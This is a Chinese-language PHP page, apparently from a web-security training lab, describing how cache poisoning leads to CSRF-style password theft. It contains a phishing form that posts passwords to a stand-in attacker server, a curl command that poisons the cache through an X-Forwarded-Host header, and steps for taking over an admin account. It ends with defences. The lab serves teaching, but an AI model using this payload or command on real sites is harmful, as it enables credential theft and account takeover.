<?php
session_start();
?>
<!DOCTYPE html>
<html lang="zh-CN">
<head><meta charset="UTF-8"><title>🔀+🔗 缓存钓鱼→CSRF密码修改</title>
<style>body{font-family:'Microsoft YaHei',sans-serif;background:#0a0e17;color:#e0e0e0;padding:20px;}.container{max-width:1000px;margin:0 auto;}h1{color:#4488ff;border-bottom:2px solid #4488ff;padding-bottom:10px;}.card{background:#121826;padding:20px;border-radius:10px;margin:20px 0;border:1px solid #1e2a45;}.exploit{background:#1a1a2e;border-left:4px solid #4488ff;padding:15px;margin:15px 0;border-radius:0 8px 8px 0;}pre{background:#0a0e17;padding:10px;border-radius:5px;}</style>
</head>
<body>
<div class="container">
    <h1>🔀 + 🔗 缓存钓鱼 → CSRF密码修改</h1>

    <div class="card">
        <h3>📖 攻击原理</h3>
        <p>攻击者通过缓存投毒修改 <code>/csrf/</code> 页面的表单提交地址(form action)，或者注入伪造的表单。</p>
        <p>用户在Nginx缓存中看到的是"正常"页面，实际填写的内容会被发送到攻击者服务器。</p>
    </div>

    <div class="exploit">
        <h3>🎣 攻击者构造的钓鱼缓存页面</h3>
        <pre>&lt;!-- 以下是通过缓存投毒注入到页面中的内容 --&gt;
&lt;form action="http://攻击者服务器/steal_password.php" method="POST"&gt;
    &lt;h2&gt;🔑 系统安全验证&lt;/h2&gt;
    &lt;p&gt;请输入当前密码以继续操作&lt;/p&gt;
    &lt;input type="password" name="current_password" placeholder="当前密码"&gt;
    &lt;input type="password" name="new_password" placeholder="新密码"&gt;
    &lt;input type="submit" value="确认修改"&gt;
&lt;/form&gt;</pre>
    </div>

    <div class="card">
        <h3>💥 完整EXP</h3>
        <pre>
# 步骤1: 使CSRF页面的资源加载指向攻击者
curl -H "X-Forwarded-Host: 钓鱼服务器.com" http://localhost/csrf/

# 步骤2: 钓鱼服务器提供恶意的CSS/JS
# 在钓鱼服务器.com/assets/ 下放置伪装成正常样式的恶意脚本
# 脚本内容：在页面中注入伪造的密码修改表单

# 步骤3: 缓存投毒后，所有访问 /csrf/ 的用户
# 都会看到钓鱼页面，填写密码后被发送到攻击者服务器

# 步骤4: 拿到密码后 → 用真实密码登录 /admin/
# 或者直接用窃取的密码做横向移动</pre>
    </div>

    <div class="card">
        <h3>🛡️ 防御</h3>
        <ul>
            <li>CSRF Token验证（这是最有效的）</li>
            <li>SameSite Cookie 属性</li>
            <li>重要操作要求输入原密码</li>
            <li>在页面中签名验证完整性</li>
        </ul>
    </div>

    <p><a href="../" style="color:#4488ff;">← 返回首页</a> | <a href="../csrf/" style="color:#ffaa00;">→ 前往CSRF模块</a></p>
</div>
</body>
</html>
